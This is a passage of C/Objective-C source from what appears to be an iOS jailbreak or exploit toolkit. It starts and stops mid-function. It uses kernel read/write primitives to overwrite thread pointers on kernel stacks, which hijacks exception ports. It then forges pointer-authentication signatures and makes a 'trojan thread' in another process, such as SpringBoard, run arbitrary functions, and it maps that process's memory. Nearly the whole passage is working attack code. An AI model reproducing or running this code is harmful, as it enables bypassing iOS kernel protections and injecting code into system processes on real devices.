        if (!kernelSP || !is_kaddr_valid(kernelSP)) {
            printf("[rc16] iter %d SP=0 retry\n", i);
            continue;
        }

        uint64_t searchBase = trunc_page(kernelSP);
        size_t searchSize = 0x4000;
        uint8_t *dataBuff = malloc(searchSize);
        if (!dataBuff) break;
        memset(dataBuff, 0, searchSize);
        kreadbuf(searchBase, dataBuff, searchSize);

        size_t foundOffset = 0;
        uint64_t foundValue = 0;
        bool found = rc16_find_ptr_match(dataBuff, searchSize, g_RC_dummyThreadTro, &foundOffset, &foundValue);
        free(dataBuff);
        if (!found) {
            printf("[rc16] iter %d dummy tro=%#llx not found at %#llx\n", i, g_RC_dummyThreadTro, searchBase);
            continue;
        }

        int replaceCount = rc16_replace_ptr_matches(searchBase, searchSize, g_RC_dummyThreadTro, targetTro);
        printf("[rc16] iter %d stack tro replace count=%d base=%#llx\n", i, replaceCount, searchBase);
        if (replaceCount <= 0) continue;

        uint64_t savedX27Addr = kstack + RC16_KERNEL_SAVED_X27;
        uint64_t savedX27Before = kread64(savedX27Addr);
        if (rc16_ptr_matches(savedX27Before, g_RC_dummyThreadTro)) {
            kwrite64(savedX27Addr, targetTro);
            printf("[rc16] iter %d saved-x27 swapped %#llx -> %#llx\n", i, savedX27Before, targetTro);
        }

        // Unblock the helper so it completes thread_set_exception_ports with
        // the swapped TRO, then restore the dummy mutex word.
        kwrite32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data, dummyOriginalMutex);
        usleep(100000);

        if (rc16_verify_exception_actions(currThread, exceptionPort, "after-stack-swap")) {
            success = true;
            break;
        }

        printf("[rc16] stack tro swap did not install actions, trying shared dummy actions\n");
        if (rc16_install_shared_dummy_exception_actions(currThread, exceptionPort,
                                                        g_RC_dummyThreadMach, g_RC_dummyThreadTro,
                                                        (uint32_t)exceptionMask) &&
            rc16_verify_exception_actions(currThread, exceptionPort, "after-shared-actions")) {
            success = true;
            break;
        }
        kwrite32(g_RC_dummyThreadAddr + off_thread_mutex_lck_mtx_data, RC16_LCK_MTX_INTERLOCK_ONLY);
    }

    // Give the helper a moment to drain out of the kernel once the mutex word
    // is back to normal; never cancel a helper that is still in-kernel.
    uint64_t helperKstack = 0;
    for (int spin = 0; spin < 5000; spin++) {
        helperKstack = thread_get_kstackptr(machThreadAddr);
        if (!helperKstack) break;
        usleep(1000);
    }
    printf("[rc16] helper cleanup kstack=%#llx success=%d\n", helperKstack, success);

    // fix17: only clear the dummy's ports when its actions array is NOT
    // aliased by the target (thread_set_exception_ports with mask 0 zeroes
    // the shared array entries, blanking the target's EXC_GUARD slot).
    if (!g_rc16_shared_transplant_applied) {
        thread_set_exception_ports(g_RC_dummyThreadMach, 0, exceptionPort,
                                   EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
    } else {
        printf("[rc16] skip dummy port clear (actions array shared with target)\n");
    }

    if (useMigFilterBypass) usleep(100000);
    return success;
}

bool set_exception_port_on_thread(mach_port_t exceptionPort, uint64_t currThread, bool useMigFilterBypass) {
    bool success = false;

    void* thread_set_exception_ports_addr = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void* pthread_exit_addr = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!thread_set_exception_ports_addr || !pthread_exit_addr) {
        printf("[%s:%d] missing thread_set_exception_ports/pthread_exit symbols\n",
               __FUNCTION__, __LINE__);
        return false;
    }
    if (!is_kaddr_valid(currThread)) {
        printf("[%s:%d] invalid target thread %#llx\n",
               __FUNCTION__, __LINE__, currThread);
        return false;
    }
    if (!g_RC_dummyThreadMach || !is_kaddr_valid(g_RC_dummyThreadAddr)) {
        printf("[%s:%d] dummy thread unavailable mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, g_RC_dummyThreadMach, g_RC_dummyThreadAddr);
        return false;
    }

    pthread_t pthread = NULL;
    int createErr = pthread_create_suspended_np(&pthread, NULL,
        (void *(*)(void *))thread_set_exception_ports_addr, NULL);
    if (createErr != 0 || !pthread) {
        printf("[%s:%d] pthread_create_suspended_np failed err=%d thread=%p\n",
               __FUNCTION__, __LINE__, createErr, pthread);
        return false;
    }

    mach_port_t machThread = pthread_mach_thread_np(pthread);
    if (!machThread) {
        printf("[%s:%d] pthread_mach_thread_np returned null for helper thread\n",
               __FUNCTION__, __LINE__);
        pthread_cancel(pthread);
        return false;
    }
    uint64_t machThreadAddr = task_get_ipc_port_kobject(task_self(), machThread);
    if (!is_kaddr_valid(machThreadAddr)) {
        printf("[%s:%d] failed to resolve helper thread kobject mach=0x%x addr=%#llx\n",
               __FUNCTION__, __LINE__, machThread, machThreadAddr);
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    if(useMigFilterBypass) {
        mig_bypass_monitor_threads(g_RC_selfThreadAddr, machThreadAddr);
    }

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64,
                                        (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        printf("[%s:%d] thread_get_state failed: 0x%x (%s)\n",
               __FUNCTION__, __LINE__, kr, mach_error_string(kr));
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    uint64_t diver = 0;
    diver = (uint64_t)state.__flags & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;

    arm_thread_state64_set_pc_fptr(state, thread_set_exception_ports_addr);
    arm_thread_state64_set_lr_fptr(state, pthread_exit_addr);

    uint64_t exceptionMask = EXC_MASK_GUARD |
                             EXC_MASK_BAD_ACCESS |
                             EXC_MASK_BAD_INSTRUCTION |
                             EXC_MASK_BREAKPOINT |
                             EXC_MASK_ARITHMETIC;

    state.__x[0] = g_RC_dummyThreadMach;
    state.__x[1] = exceptionMask;
    state.__x[2] = exceptionPort;
    state.__x[3] = EXCEPTION_STATE | MACH_EXCEPTION_CODES;
    state.__x[4] = ARM_THREAD_STATE64;

    if(useMigFilterBypass)
        usleep(100000);

    if (!thread_set_state_wrapper(machThread, machThreadAddr,
                                  (arm_thread_state64_internal *)&state))
    {
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    if(useMigFilterBypass)
        usleep(100000);

    thread_set_mutex(g_RC_dummyThreadAddr, g_RC_selfThreadCtid);

    if (!thread_resume_wrapper(machThread))
    {
        pthread_cancel(pthread);
        mach_port_deallocate(mach_task_self_, machThread);
        return false;
    }

    for (int i = 0; i < 10; i++)
    {
        usleep(200000);

        uint64_t kstack = thread_get_kstackptr(machThreadAddr);
        if (!is_kaddr_valid(kstack)) {
            printf("[%s:%d] Failed to get valid kstack (%#llx). Retry...\n",
                   __FUNCTION__, __LINE__, kstack);
            continue;
        }

        uint64_t kernelSP = kread64(kstack + off_arm_kernel_saved_state_sp);
        if (!is_kaddr_valid(kernelSP)) {
            printf("[%s:%d] Failed to get valid SP (%#llx). Retry...\n",
                   __FUNCTION__, __LINE__, kernelSP);
            continue;
        }
        usleep(100);

        uint64_t pageBase = trunc_page(kernelSP) + 0x3000ULL;
        if (!is_kaddr_valid(pageBase)) {
            printf("[%s:%d] invalid helper stack probe page %#llx\n",
                   __FUNCTION__, __LINE__, pageBase);
            continue;
        }
        char dataBuff[0x1000];
        memset(dataBuff, 0, 0x1000);
        kreadbuf(pageBase, &dataBuff, 0x1000);

        uint64_t needleVal = g_RC_dummyThreadTro;
        void *match = memmem(dataBuff, 0x1000, &needleVal, sizeof(needleVal));
        if (!match) {
            printf("[%s:%d] Couldn't find g_RC_dummyThreadTro\n", __FUNCTION__, __LINE__);
            continue;
        }
        size_t foundOffset = (size_t)((uint8_t *)match - (uint8_t *)dataBuff);
        uint64_t found = (uint64_t)foundOffset + 0x3000;
        memset(dataBuff, 0, 0x1000);

        bool correctTro = false;
        uint64_t checkAddr = trunc_page(kernelSP) + found + 0x18ULL;
        uint64_t checkVal  = kread64(checkAddr);

        uint64_t checkAddr2 = trunc_page(kernelSP) + found + 0x10ULL;   // on iPad 7(arm64)/18.3.2, offsets may be different
        uint64_t checkVal2  = kread64(checkAddr2);

        if (checkVal == exceptionMask || checkVal2 == exceptionMask) {
            correctTro = true;
        } else {
            printf("[%s:%d] Wrong tro (%#llx/%#llx != %#llx). Retry...\n",
                   __FUNCTION__, __LINE__, checkVal, checkVal2, exceptionMask);
//            printf("[%s:%d] Wrong tro = 0x%llx (kread64 from 0x%llx, trunc_page(kernelSP) = 0x%llx), Retry...\n", __FUNCTION__, __LINE__, checkVal, checkAddr, trunc_page(kernelSP));
//            khexdump(trunc_page(kernelSP), 0x4000);
//            while(1) {};
            continue;
        }

        if (found && correctTro) {
            if (thread_get_task(currThread) == g_RC_taskAddr) {
                uint64_t tro = thread_get_t_tro(currThread);
                if (!is_kaddr_valid(tro)) {
                    printf("[%s:%d] target thread tro invalid %#llx\n",
                           __FUNCTION__, __LINE__, tro);
                    continue;
                }
                kwrite64(trunc_page(kernelSP) + found, tro);
                success = true;
                break;
            } else {
                printf("[%s:%d] got empty tro, skip writing\n", __FUNCTION__, __LINE__);
            }
        } else {
            NSLog(@"[%s:%d] didnt find tro for 0x%llx", __FUNCTION__, __LINE__, (uint64_t)currThread);
        }
    }

    thread_set_mutex(g_RC_dummyThreadAddr, 0x40000000);

    thread_set_exception_ports(g_RC_dummyThreadMach, 0, exceptionPort, EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);

    if(useMigFilterBypass)
        usleep(100000);

    mach_port_deallocate(mach_task_self_, machThread);
    return success;
}

int g_RC_inlineSign = 0;   // 1 = sign with the inline pacia (shared user IA key)
int g_RC_plainDisc  = 0;   // 1 = plain "pc"/"lr" discriminator, 0 = blended
// BUG-072: per-process PAC keys discovered by the runtime scan (thread or task).
uint64_t g_RC_pacKeyA = 0, g_RC_pacKeyB = 0;
int g_RC_pacKeyFound = 0;

void sign_state(uint64_t signingThread, arm_thread_state64_internal *state, uint64_t pc, uint64_t lr)
{
    reap_dead_port_names_if_needed("sign_state");

    if(gIsPACSupported) {
        // The kernel's machine_thread_state_convert_from_user clears the
        // kernel-signed flag, then picks the discriminator from the resulting
        // flags: PC plain iff bit 0x4 (KERNEL_SIGNED_PC) or diversifier==0,
        // else blend(diver,"pc"); LR plain iff bit 0x8 or diversifier==0. Since
        // we clear those bits (we are supplying a user PC/LR), the discriminator
        // MUST be computed AFTER the clear or the kernel's set_state auth fails
        // and the target faults at function entry (the getpid bootstrap).
        if (pc) {
            state->__flags &= ~__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_PC;
            uint32_t f = state->__flags;
            uint64_t d = (uint64_t)f & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;
            uint64_t discPC = ((f & 0x4) || d == 0)
                ? ptrauth_string_discriminator_special("pc")
                : ptrauth_blend_discriminator_wrapper(d, ptrauth_string_discriminator_special("pc"));
            state->__pc = g_RC_inlineSign ? pacia(pc, discPC)
                          : (g_RC_pacKeyFound ? remote_pac_ex(pc, discPC, g_RC_pacKeyA, g_RC_pacKeyB)
                                              : remote_pac(signingThread, pc, discPC));
        }
        if (lr) {
            state->__flags &= ~(__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_LR |
                                __DARWIN_ARM_THREAD_STATE64_FLAGS_IB_SIGNED_LR);
            uint32_t f = state->__flags;
            uint64_t d = (uint64_t)f & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;
            uint64_t discLR = ((f & 0x8) || d == 0)
                ? ptrauth_string_discriminator_special("lr")
                : ptrauth_blend_discriminator_wrapper(d, ptrauth_string_discriminator_special("lr"));
            state->__lr = g_RC_inlineSign ? pacia(lr, discLR)
                          : (g_RC_pacKeyFound ? remote_pac_ex(lr, discLR, g_RC_pacKeyA, g_RC_pacKeyB)
                                              : remote_pac(signingThread, lr, discLR));
        }
        return;
    }

    if(!gIsPACSupported) {
        if (pc) state->__pc = pc;
        if (lr) state->__lr = lr;
    }
}

bool remote_call_current_success(void)
{
    return g_RC_success;
}

int remote_call_current_pid(void)
{
    return g_RC_pid;
}

bool remote_call_uses_vphone_bridge(void)
{
    return g_RC_vphoneBridge;
}

int remote_call_set_stable_timeout_floor_ms(int timeoutMS)
{
    int previous = g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 10000;
    g_RC_stableExceptionTimeoutFloorMS = timeoutMS > 0 ? timeoutMS : 10000;
    return previous;
}

uint64_t do_remote_call_temp(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    uint64_t res = do_remote_call_temp_internal(timeout, name, x0, x1, x2, x3, x4, x5, x6, x7);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

uint64_t do_remote_call_temp_internal(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    int floorTimeout = g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 10000;
    int newTimeout = (floorTimeout > timeout) ? floorTimeout : timeout;
    uint64_t pcAddr = native_strip((uint64_t)dlsym(RTLD_DEFAULT, name));

    ExceptionMessage exc;
    if (!wait_exception(g_RC_firstExceptionPort, &exc, newTimeout, false)) {
        printf("[%s:%d] Don't receive first exception on original thread\n", __FUNCTION__, __LINE__);
        g_RC_success = false;
        return 0;
    }

    exc.threadState.__x[0] = x0;
    exc.threadState.__x[1] = x1;
    exc.threadState.__x[2] = x2;
    exc.threadState.__x[3] = x3;
    exc.threadState.__x[4] = x4;
    exc.threadState.__x[5] = x5;
    exc.threadState.__x[6] = x6;
    exc.threadState.__x[7] = x7;
    sign_state(g_RC_trojanThreadAddr, &exc.threadState, pcAddr, FAKE_LR_TROJAN_CREATOR);
    reply_with_state(&exc, &exc.threadState);

    if (timeout < 0) {
        printf("[%s:%d] Trojan thread cleanup\n", __FUNCTION__, __LINE__);
        return 0;
    }

    ExceptionMessage exc2;
    if (!wait_exception(g_RC_firstExceptionPort, &exc2, newTimeout, false)) {
        printf("[%s:%d] Don't receive second exception on original thread\n", __FUNCTION__, __LINE__);
        g_RC_success = false;
        return 0;
    }
    // If the thread faulted at the target function's own entry, the PAC
    // signature was not accepted (BUG-068). Park it at the fake LR marker so
    // the target process does not die, then fail the call cleanly (matches
    // lara doRemoteCall's "faulted at function entry" handling).
    if (native_strip(exc2.threadState.__pc) == pcAddr) {
        printf("[%s:%d] %s faulted at function entry pc=0x%llx — parking\n",
               __FUNCTION__, __LINE__, name, exc2.threadState.__pc);
        sign_state(g_RC_trojanThreadAddr, &exc2.threadState, FAKE_LR_TROJAN_CREATOR, FAKE_LR_TROJAN_CREATOR);
        reply_with_state(&exc2, &exc2.threadState);
        g_RC_success = false;
        return 0;
    }
    uint64_t retValue = exc2.threadState.__x[0];
    reply_with_state(&exc2, &exc2.threadState);
    if (remote_call_should_log_result(name, false))
        printf("[%s:%d] %s func's retValue = 0x%llx(%llu)\n", __FUNCTION__, __LINE__, name, retValue, retValue);
    if(strcmp(name, "getpid") == 0 && retValue == 0) {
        printf("[%s:%d] getpid failed\n", __FUNCTION__, __LINE__);
        g_RC_success = false;
    }
    return retValue;
}

uint64_t do_remote_call_stable(int timeout, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    uint64_t res = 0;
    if (g_RC_vphoneBridge) {
        if (timeout >= 0)
            res = rc_vphone_bridge_call(2, 0, name, x0, x1, x2, x3, x4, x5, x6, x7);
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return res;
    }

    if (!g_RC_creatingExtraThread) {
        res = do_remote_call_temp_internal(timeout, name, x0, x1, x2, x3, x4, x5, x6, x7);
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return res;
    }

    uint64_t pcAddr = (uint64_t)dlsym(RTLD_DEFAULT, name);
    if (!pcAddr) {
        printf("[%s:%d] Unable to find symbol: %s\n", __FUNCTION__, __LINE__, name);
        g_RC_success = false;
        pthread_mutex_unlock(&g_universal_ipc_mutex);
        return 0;
    }
    res = do_remote_call_stable_addr_internal(timeout, pcAddr, name, x0, x1, x2, x3, x4, x5, x6, x7);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

uint64_t do_remote_call_stable_addr(int timeout, uint64_t pcAddr, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    uint64_t res = do_remote_call_stable_addr_internal(timeout, pcAddr, name, x0, x1, x2, x3, x4, x5, x6, x7);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

uint64_t do_remote_call_stable_addr_internal(int timeout, uint64_t pcAddr, const char *name,
    uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
    uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
{
    if (g_RC_vphoneBridge) {
        if (timeout < 0) return 0;
        if (rc_vphone_bridge_unsafe_addr_call_name(name)) {
            printf("[VPHONE-BRIDGE] blocked unsafe addr-call name=%s addr=%#llx\n",
                   name ?: "(null)", pcAddr);
            g_RC_success = false;
            return 0;
        }
        return rc_vphone_bridge_call(3, pcAddr, name, x0, x1, x2, x3, x4, x5, x6, x7);
    }

    if (!g_RC_creatingExtraThread)
        return 0;

    if (!pcAddr) {
        printf("[%s:%d] NULL function pointer: %s\n", __FUNCTION__, __LINE__, name ?: "(addr-call)");
        g_RC_success = false;
        return 0;
    }
    int floorTimeout = g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 10000;
    int newTimeout = (floorTimeout > timeout) ? floorTimeout : timeout;

    ExceptionMessage exc;
    if (!wait_exception(g_RC_secondExceptionPort, &exc, newTimeout, false)) {
        printf("[%s:%d] Don't receive first exception on new thread\n", __FUNCTION__, __LINE__);
        g_RC_success = false;
        return 0;
    }

    exc.threadState.__x[0] = x0;
    exc.threadState.__x[1] = x1;
    exc.threadState.__x[2] = x2;
    exc.threadState.__x[3] = x3;
    exc.threadState.__x[4] = x4;
    exc.threadState.__x[5] = x5;
    exc.threadState.__x[6] = x6;
    exc.threadState.__x[7] = x7;
    sign_state(g_RC_trojanThreadAddr, &exc.threadState, pcAddr, FAKE_LR_TROJAN);
    reply_with_state(&exc, &exc.threadState);

    if (timeout < 0) {
        printf("[%s:%d] Trojan thread cleanup\n", __FUNCTION__, __LINE__);
        return 0;
    }

    ExceptionMessage exc2;
    if (!wait_exception(g_RC_secondExceptionPort, &exc2, newTimeout, false)) {
        printf("[%s:%d] Don't receive second exception on new thread\n", __FUNCTION__, __LINE__);
        g_RC_success = false;
        return 0;
    }
    uint64_t retValue = exc2.threadState.__x[0];
    reply_with_state(&exc2, &exc2.threadState);
    if (remote_call_should_log_result(name, true))
        printf("[%s:%d] %s func's retValue = 0x%llx(%llu)\n", __FUNCTION__, __LINE__, name ?: "(addr-call)", retValue, retValue);
    return retValue;
}

bool restore_trojan_thread(arm_thread_state64_internal *state)
{
    ExceptionMessage exc;
    int restoreTimeoutMS = g_RC_stableExceptionTimeoutFloorMS > 0 ? g_RC_stableExceptionTimeoutFloorMS : 20000;
    if (restoreTimeoutMS < 1000) restoreTimeoutMS = 1000;
    if (!wait_exception(g_RC_firstExceptionPort, &exc, restoreTimeoutMS, false)) {
        printf("[%s:%d] Failed to receive exception while restoring within %dms\n",
               __FUNCTION__, __LINE__, restoreTimeoutMS);
        return false;
    }

    state->__flags = exc.threadState.__flags;
    sign_state(g_RC_trojanThreadAddr, state, state->__pc, state->__lr);
    reply_with_state(&exc, state);
    return true;
}

// A parked trojan thread is a thread we replied to with a fake LR marker and
// that is now sitting in exception delivery, waiting for our reply. Destroying
// the exception port while that message is in flight hands the fault to the
// task's default handler — on 16.x that is SpringBoard dying with a PC
// alignment SIGBUS at the 0x401 marker. Every teardown must answer a pending
// exception first, so the thread is either restored to its original state or
// never parked at all.
static bool restore_parked_thread_quick(int timeoutMS)
{
    if (!g_RC_trojanThreadAddr || !g_RC_firstExceptionPort) return false;
    if (g_RC_vphoneBridge || !g_RC_originalState.__pc) return false;

    ExceptionMessage exc;
    if (!wait_exception(g_RC_firstExceptionPort, &exc, timeoutMS, false)) return false;

    arm_thread_state64_internal state = g_RC_originalState;
    state.__flags = exc.threadState.__flags;
    sign_state(g_RC_trojanThreadAddr, &state, state.__pc, state.__lr);
    reply_with_state(&exc, &state);
    printf("[%s:%d] Answered parked trojan thread before teardown\n", __FUNCTION__, __LINE__);
    return true;
}

void abandon_remote_call(void) {
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    abandon_remote_call_internal();
    pthread_mutex_unlock(&g_universal_ipc_mutex);
}

void abandon_remote_call_internal(void) {
    if (g_RC_vphoneBridge) {
        g_RC_vphoneBridge = false;
        g_RC_success = false;
        g_RC_pid = 0;
        g_RC_threadList = [NSMutableArray new];
        return;
    }

    // Skip every SB-side IPC. Caller has decided that the remote task is dead
    // (typically SpringBoard finished a respawn). Touching the dead trojan
    // would hang for the call timeout. Local resources still need releasing.
    // Before dropping the ports, answer a still-pending exception so a parked
    // thread can never fall through to the task's default handler (0x401).
    (void)restore_parked_thread_quick(250);
    if (gBlackSwordIOSBelow17) rc16_restore_exception_actions();
    destroy_exception_port(g_RC_firstExceptionPort);
    destroy_exception_port(g_RC_secondExceptionPort);
    if (g_RC_dummyThread) pthread_cancel(g_RC_dummyThread);
    if (MACH_PORT_VALID(g_RC_dummyThreadMach)) {
        mach_port_deallocate(mach_task_self_, g_RC_dummyThreadMach);
    }
    clear_remote_shmem_cache();
    (void)reap_dead_port_names("abandon_remote_call");
    g_RC_taskAddr = 0;
    g_RC_firstExceptionPort = MACH_PORT_NULL;
    g_RC_secondExceptionPort = MACH_PORT_NULL;
    g_RC_firstExceptionPortAddr = 0;
    g_RC_secondExceptionPortAddr = 0;
    g_RC_dummyThread = NULL;
    g_RC_dummyThreadMach = MACH_PORT_NULL;
    g_RC_dummyThreadAddr = 0;
    g_RC_dummyThreadTro = 0;
    g_RC_selfThreadAddr = 0;
    g_RC_selfThreadCtid = 0;
    g_RC_vmMap = 0;
    g_RC_callThreadAddr = 0;
    g_RC_trojanThreadAddr = 0;
    g_RC_pid = 0;
    g_RC_success = false;
    g_RC_creatingExtraThread = false;
    g_RC_vphoneBridge = false;
    g_RC_trojanMem = 0;
    g_RC_threadList = [NSMutableArray new];
}

int destroy_remote_call(void) {
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    int res = destroy_remote_call_internal();
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

int destroy_remote_call_internal(void) {
    if (g_RC_vphoneBridge) {
        g_RC_vphoneBridge = false;
        g_RC_pid = 0;
        g_RC_success = false;
        g_RC_threadList = [NSMutableArray new];
        return 0;
    }

    if (!remote_call_has_local_state()) {
        clear_remote_shmem_cache();
        (void)reap_dead_port_names("destroy_remote_call");
        g_RC_success = false;
        g_RC_threadList = [NSMutableArray new];
        return 0;
    }

    if (g_RC_trojanMem) {
        do_remote_call_stable(100, "munmap", g_RC_trojanMem, PAGE_SIZE, 0, 0, 0, 0, 0, 0);
        g_RC_trojanMem = 0;
    }
    if (g_RC_creatingExtraThread) {
        do_remote_call_stable(-1, "pthread_exit", 0, 0, 0, 0, 0, 0, 0, 0);
    }
    else {
        restore_trojan_thread(&g_RC_originalState);
    }

    destroy_exception_port(g_RC_firstExceptionPort);
    destroy_exception_port(g_RC_secondExceptionPort);
    if (g_RC_dummyThread) pthread_cancel(g_RC_dummyThread);
    if (MACH_PORT_VALID(g_RC_dummyThreadMach)) {
        mach_port_deallocate(mach_task_self_, g_RC_dummyThreadMach);
    }
    clear_remote_shmem_cache();
    (void)reap_dead_port_names("destroy_remote_call");
    g_RC_taskAddr = 0;
    g_RC_firstExceptionPort = MACH_PORT_NULL;
    g_RC_secondExceptionPort = MACH_PORT_NULL;
    g_RC_firstExceptionPortAddr = 0;
    g_RC_secondExceptionPortAddr = 0;
    g_RC_dummyThread = NULL;
    g_RC_dummyThreadMach = MACH_PORT_NULL;
    g_RC_dummyThreadAddr = 0;
    g_RC_dummyThreadTro = 0;
    g_RC_selfThreadAddr = 0;
    g_RC_selfThreadCtid = 0;
    g_RC_vmMap = 0;
    g_RC_callThreadAddr = 0;
    g_RC_trojanThreadAddr = 0;
    g_RC_pid = 0;
    g_RC_success = false;
    g_RC_creatingExtraThread = false;
    g_RC_vphoneBridge = false;
    g_RC_trojanMem = 0;

    g_RC_threadList = [NSMutableArray new];

    return 0;
}

bool remote_call_has_local_state(void) {
    return g_RC_vphoneBridge ||
           g_RC_taskAddr ||
           MACH_PORT_VALID(g_RC_firstExceptionPort) ||
           MACH_PORT_VALID(g_RC_secondExceptionPort) ||
           g_RC_firstExceptionPortAddr ||
           g_RC_secondExceptionPortAddr ||
           g_RC_dummyThread ||
           MACH_PORT_VALID(g_RC_dummyThreadMach) ||
           g_RC_dummyThreadAddr ||
           g_RC_dummyThreadTro ||
           g_RC_vmMap ||
           g_RC_callThreadAddr ||
           g_RC_trojanThreadAddr ||
           g_RC_pid ||
           g_RC_trojanMem;
}

struct VMShmem *get_shmem_from_cache(uint64_t pageAddr)
{
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (g_RC_shmemCache[i].used && g_RC_shmemCache[i].remoteAddress == pageAddr) {
            g_RC_shmemUseCounter[i] = ++g_RC_shmemClock;
            return &g_RC_shmemCache[i];
        }
    }
    return NULL;
}

struct VMShmem *put_shmem_in_cache(struct VMShmem *shmem)
{
    int slot = -1;
    for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
        if (!g_RC_shmemCache[i].used) { slot = i; break; }
    }
    if (slot < 0) {
        uint64_t oldest = UINT64_MAX;
        for (int i = 0; i < SHMEM_CACHE_SIZE; i++) {
            if (g_RC_shmemUseCounter[i] < oldest) {
                oldest = g_RC_shmemUseCounter[i];
                slot = i;
            }
        }
        if (slot < 0) {
            printf("[%s:%d] g_RC_shmemCache eviction failed\n", __FUNCTION__, __LINE__);
            return NULL;
        }
        release_shmem_slot(slot);
        uint64_t events = ++g_RC_shmemEvictions;
        if (events == 1 || (events % 256) == 0) {
            printf("[RemoteCall] shmem cache LRU evicted slot=%d events=%llu\n",
                   slot, (unsigned long long)events);
        }
    }
    g_RC_shmemCache[slot] = *shmem;
    g_RC_shmemCache[slot].used = true;
    g_RC_shmemUseCounter[slot] = ++g_RC_shmemClock;
    return &g_RC_shmemCache[slot];
}

struct VMShmem *get_shmem_for_page(uint64_t pageAddr)
{
    struct VMShmem *cached = get_shmem_from_cache(pageAddr);
    if (cached) return cached;
    // fix18: a stale/zero channel map must fail the read gracefully, never
    // feed garbage into the kernel vm walk (guard-panicked BlackSword at 15:49).
    if (!g_RC_vmMap || !is_kaddr_valid(g_RC_vmMap)) return NULL;

    struct VMShmem newShmem = vm_map_remote_page(g_RC_vmMap, pageAddr);
    if (!newShmem.localAddress) {
        static volatile uint64_t shmemFailureEvents = 0;
        uint64_t events = __sync_add_and_fetch(&shmemFailureEvents, 1);
        if (events == 1 || (events % 64) == 0) {
            printf("[RemoteCall] shmem map failed page=0x%llx event=%llu\n",
                   pageAddr, (unsigned long long)events);
        }
        return NULL;
    }
    return put_shmem_in_cache(&newShmem);
}

bool remote_read(uint64_t src, void *dst, uint64_t size)
{
    pthread_once(&g_universal_ipc_mutex_once, init_universal_mutex);
    pthread_mutex_lock(&g_universal_ipc_mutex);
    bool res = remote_read_internal(src, dst, size);
    pthread_mutex_unlock(&g_universal_ipc_mutex);
    return res;
}

bool remote_read_internal(uint64_t src, void *dst, uint64_t size)
{
    if (g_RC_vphoneBridge)
        return rc_vphone_bridge_read(src, dst, size);

    if (!src || !dst || !size) return false;
    uint64_t dstAddr = (uint64_t)(uintptr_t)dst;
    uint64_t until = src + size;

    while (src < until) {
        uint64_t remaining = until - src;
        uint64_t offs      = src & PAGE_MASK;
        uint64_t roundUp   = (src + PAGE_SIZE) & ~PAGE_MASK;
        uint64_t copyCount = (roundUp - src < remaining) ? (roundUp - src) : remaining;
        uint64_t pageAddr  = src & ~PAGE_MASK;

        struct VMShmem *page = get_shmem_for_page(pageAddr);
        if (!page) {
            static volatile uint64_t readFailureEvents = 0;
            uint64_t event = __sync_add_and_fetch(&readFailureEvents, 1);
            if (event == 1 || (event % 128ULL) == 0) {
                printf("[%s:%d] remote_read failed: unable to find remote page (event=%llu)\n",
                       __FUNCTION__, __LINE__, (unsigned long long)event);
            }
            return false;
        }
        memcpy((void *)(uintptr_t)dstAddr, (void *)(uintptr_t)(page->localAddress + offs), (size_t)copyCount);
        src     += copyCount;
        dstAddr += copyCount;
    }
    return true;
}

uint64_t remote_read64(uint64_t src)
{
    uint64_t val = 0;
    if (!remote_read(src, &val, sizeof(val))) return 0;
    return val;
}

void remote_hexdump(uint64_t remoteAddr, size_t size)
{
